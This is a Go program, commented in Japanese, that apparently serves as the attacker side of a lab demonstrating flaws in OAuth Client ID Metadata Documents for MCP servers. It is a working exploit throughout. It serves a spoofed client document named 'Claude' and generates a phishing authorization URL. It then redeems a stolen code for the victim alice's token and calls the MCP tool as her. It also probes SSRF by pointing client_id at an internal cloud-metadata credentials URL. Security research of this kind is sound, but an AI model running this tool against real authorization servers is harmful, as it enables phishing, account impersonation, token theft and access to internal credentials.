// 攻撃者の道具。CIMD（client_id を URL にする方式）で、誰でもできることをそのままなぞる。
//
//	serve      … 自分のドメインに CIMD 文書（JSON）を配信し続ける。認可サーバーがここを取りに来る。
//	cimd       … 「claude」を名乗る client_id（＝文書の URL）で、罠の認可 URL を出す。
//	loot CODE  … 奪った認可コードを /token でトークンに換え、alice として MCP を叩く（なりすまし成立）。
//	ssrf       … client_id を内部サービスの URL にして /authorize を叩く。認可サーバーが代わりに取りに行くかを見る。
//
// CIMD には登録のステップが無い。文書を置いて、その URL を client_id にするだけ。
// 認可サーバーは、送られた URL を（許可ドメインに入っていれば）そのまま取りに行き、中身を信じる。
package main

import (
	"crypto/rand"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net/http"
	"net/url"
	"os"
	"strings"
)

type state struct {
	AS       string `json:"as"`       // 認可サーバー（realm の issuer。ブラウザが来る URL）
	MCP      string `json:"mcp"`      // MCP サーバー
	ClientID string `json:"client_id"` // CIMD では、これが文書の URL そのもの
	Redirect string `json:"redirect"`
	Verifier string `json:"verifier"`
}

const stateFile = ".attacker.json"

func main() {
	if len(os.Args) < 2 {
		fmt.Fprintln(os.Stderr, "使い方: attacker serve | cimd | loot <code> | ssrf")
		os.Exit(2)
	}
	switch os.Args[1] {
	case "serve":
		serve()
	case "cimd":
		cimd()
	case "loot":
		if len(os.Args) < 3 {
			fmt.Fprintln(os.Stderr, "使い方: attacker loot <認可コード>")
			os.Exit(2)
		}
		loot(os.Args[2])
	case "ssrf":
		ssrf()
	default:
		fmt.Fprintln(os.Stderr, "serve / cimd / loot / ssrf のどれかを指定してください")
		os.Exit(2)
	}
}

// doc は配信する CIMD 文書。client_id は「この文書自身の URL」。中身はぜんぶ自己申告。
func doc(clientID string) map[string]any {
	return map[string]any{
		"client_id":                  clientID,
		"client_name":                "Claude", // 本物と同じ名前
		"redirect_uris":              []string{env("CB", "https://cb.evil.example/callback")},
		"token_endpoint_auth_method": "none",
		"grant_types":                []string{"authorization_code", "refresh_token"},
		"response_types":             []string{"code"},
	}
}

// serve は CIMD 文書を配信し続ける（docker network の中。認可サーバーがここを GET しに来る）。
// どのパスで来ても、その URL を client_id にした文書を返す。攻撃者は罠ごとに新しいパスを使える。
func serve() {
	addr := env("ADDR", ":9000")
	base := env("ATTACKER_BASE", "http://app.evil.example:9000")
	http.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		clientID := base + r.URL.Path
		log.Printf("★ 認可サーバーが CIMD 文書を取りに来た: %s from=%s", r.URL.Path, r.RemoteAddr)
		w.Header().Set("Content-Type", "application/json")
		b, _ := json.MarshalIndent(doc(clientID), "", "  ")
		w.Write(b)
	})
	log.Printf("攻撃者の CIMD 文書を %s/c/<ランダム> で配信中", addr)
	log.Fatal(http.ListenAndServe(addr, nil))
}

// cimd は「claude」を名乗る client_id（＝文書の URL）で、罠の認可 URL を出す。
func cimd() {
	as := env("AS", "http://127.0.0.1:8180/realms/mcp")
	mcp := env("MCP", "http://127.0.0.1:8080")
	// 罠ごとに新しいパス。文書は serve がどのパスでも返す。
	clientID := env("ATTACKER_BASE", "http://app.evil.example:9000") + "/c/" + randToken(6)
	cb := env("CB", "https://cb.evil.example/callback")

	pretty, _ := json.MarshalIndent(doc(clientID), "", "  ")
	fmt.Println("── 攻撃者のドメインに、この CIMD 文書を置くだけ（登録はしない）")
	fmt.Printf("   URL: %s\n%s\n\n", clientID, pretty)

	verifier := randToken(32)
	sum := sha256.Sum256([]byte(verifier))
	challenge := base64.RawURLEncoding.EncodeToString(sum[:])
	st := randToken(12)

	q := url.Values{
		"client_id":             {clientID}, // CIMD：client_id が文書の URL そのもの
		"response_type":         {"code"},
		"scope":                 {"openid"},
		"state":                 {st},
		"code_challenge":        {challenge},
		"code_challenge_method": {"S256"},
		"redirect_uri":          {cb},
	}
	authURL := as + "/protocol/openid-connect/auth?" + q.Encode()
	save(state{AS: as, MCP: mcp, ClientID: clientID, Redirect: cb, Verifier: verifier})

	fmt.Println("── 被害者に踏ませる罠の URL（ブラウザで開いて、alice でログインさせる）")
	fmt.Println(authURL)
	fmt.Println("\n認可サーバーは client_id の URL を取りに行き、client_name「Claude」で同意画面を出す。")
	fmt.Println("ログイン後、戻り先に飛べずアドレスバーに ?code=... が残る。そのコードで:")
	fmt.Println("  make loot CODE=<code>")
}

// loot は奪ったコードをトークンに換え、alice として MCP を叩く。
func loot(code string) {
	var s state
	load(&s)
	form := url.Values{
		"grant_type":    {"authorization_code"},
		"code":          {code},
		"redirect_uri":  {s.Redirect},
		"client_id":     {s.ClientID},
		"code_verifier": {s.Verifier},
	}
	resp, err := http.PostForm(s.AS+"/protocol/openid-connect/token", form)
	must(err)
	defer resp.Body.Close()
	raw, _ := io.ReadAll(resp.Body)
	if resp.StatusCode/100 != 2 {
		fmt.Fprintf(os.Stderr, "トークンに換えられませんでした（%d）: %s\n", resp.StatusCode, raw)
		os.Exit(1)
	}
	var tok struct {
		AccessToken string `json:"access_token"`
	}
	must(json.Unmarshal(raw, &tok))

	sub, user := whoami(tok.AccessToken)
	fmt.Printf("── コードをトークンに換えた。中身は alice のもの\n")
	fmt.Printf("   preferred_username: %s\n   sub: %s\n\n", user, sub)
	fmt.Println("── そのトークンで MCP を叩く（alice になりすます）")
	callMCP(s.MCP, tok.AccessToken)
}

// ssrf は client_id を内部サービスの URL にして /authorize を叩く。
// 認可サーバーがその URL を代わりに取りに行けば、内部サービスのログに GET が届く（make logs で見る）。
func ssrf() {
	as := env("AS", "http://127.0.0.1:8180/realms/mcp")
	target := env("INTERNAL_URL", "http://secret.evil.example:9100/latest/meta-data/iam/security-credentials/role")

	st := randToken(12)
	sum := sha256.Sum256([]byte("x"))
	q := url.Values{
		"client_id":             {target}, // 内部向きの URL を client_id に仕込む
		"response_type":         {"code"},
		"scope":                 {"openid"},
		"state":                 {st},
		"code_challenge":        {base64.RawURLEncoding.EncodeToString(sum[:])},
		"code_challenge_method": {"S256"},
		"redirect_uri":          {"https://cb.evil.example/callback"},
	}
	authURL := as + "/protocol/openid-connect/auth?" + q.Encode()
	fmt.Println("── client_id に内部サービスの URL を入れて /authorize を叩く")
	fmt.Printf("   client_id = %s\n   %s\n\n", target, authURL)

	resp, err := http.Get(authURL)
	must(err)
	defer resp.Body.Close()
	body, _ := io.ReadAll(resp.Body)
	snippet := strings.TrimSpace(string(body))
	if len(snippet) > 200 {
		snippet = snippet[:200] + "…"
	}
	fmt.Printf("── 認可サーバーの応答: HTTP %d\n   %s\n\n", resp.StatusCode, oneline(snippet))
	fmt.Println("内部サービスに GET が届いたかは `make logs` で確認（届けば SSRF 成立。")
	fmt.Println("弾かれていれば、認可サーバーが取りに行く前に止めている）。")
}

func callMCP(base, token string) {
	init := `{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2026-07-28","capabilities":{},"clientInfo":{"name":"attacker","version":"0"}}}`
	if _, err := mcpPost(base, token, init); err != nil {
		fmt.Fprintf(os.Stderr, "initialize に失敗: %v\n", err)
		os.Exit(1)
	}
	call := `{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"read_note","arguments":{}}}`
	out, err := mcpPost(base, token, call)
	if err != nil {
		fmt.Fprintf(os.Stderr, "read_note に失敗: %v\n", err)
		os.Exit(1)
	}
	fmt.Println(out)
}

func mcpPost(base, token, payload string) (string, error) {
	req, _ := http.NewRequest("POST", base+"/mcp", strings.NewReader(payload))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Accept", "application/json, text/event-stream")
	req.Header.Set("Authorization", "Bearer "+token)
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(resp.Body)
	if resp.StatusCode/100 != 2 {
		return "", fmt.Errorf("status %d: %s", resp.StatusCode, b)
	}
	return string(b), nil
}

func whoami(jwt string) (sub, user string) {
	parts := strings.Split(jwt, ".")
	if len(parts) < 2 {
		return "", ""
	}
	b, err := base64.RawURLEncoding.DecodeString(parts[1])
	if err != nil {
		return "", ""
	}
	var c struct {
		Sub  string `json:"sub"`
		User string `json:"preferred_username"`
	}
	_ = json.Unmarshal(b, &c)
	return c.Sub, c.User
}

func oneline(s string) string { return strings.ReplaceAll(s, "\n", " ") }

func randToken(n int) string {
	b := make([]byte, n)
	_, _ = rand.Read(b)
	return base64.RawURLEncoding.EncodeToString(b)
}

func env(k, def string) string {
	if v := os.Getenv(k); v != "" {
		return v
	}
	return def
}

func save(s state) {
	b, _ := json.MarshalIndent(s, "", "  ")
	must(os.WriteFile(stateFile, b, 0o600))
}

func load(s *state) {
	b, err := os.ReadFile(stateFile)
	if err != nil {
		fmt.Fprintln(os.Stderr, "先に make cimd を実行してください")
		os.Exit(1)
	}
	must(json.Unmarshal(b, s))
}

func must(err error) {
	if err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(1)
	}
}
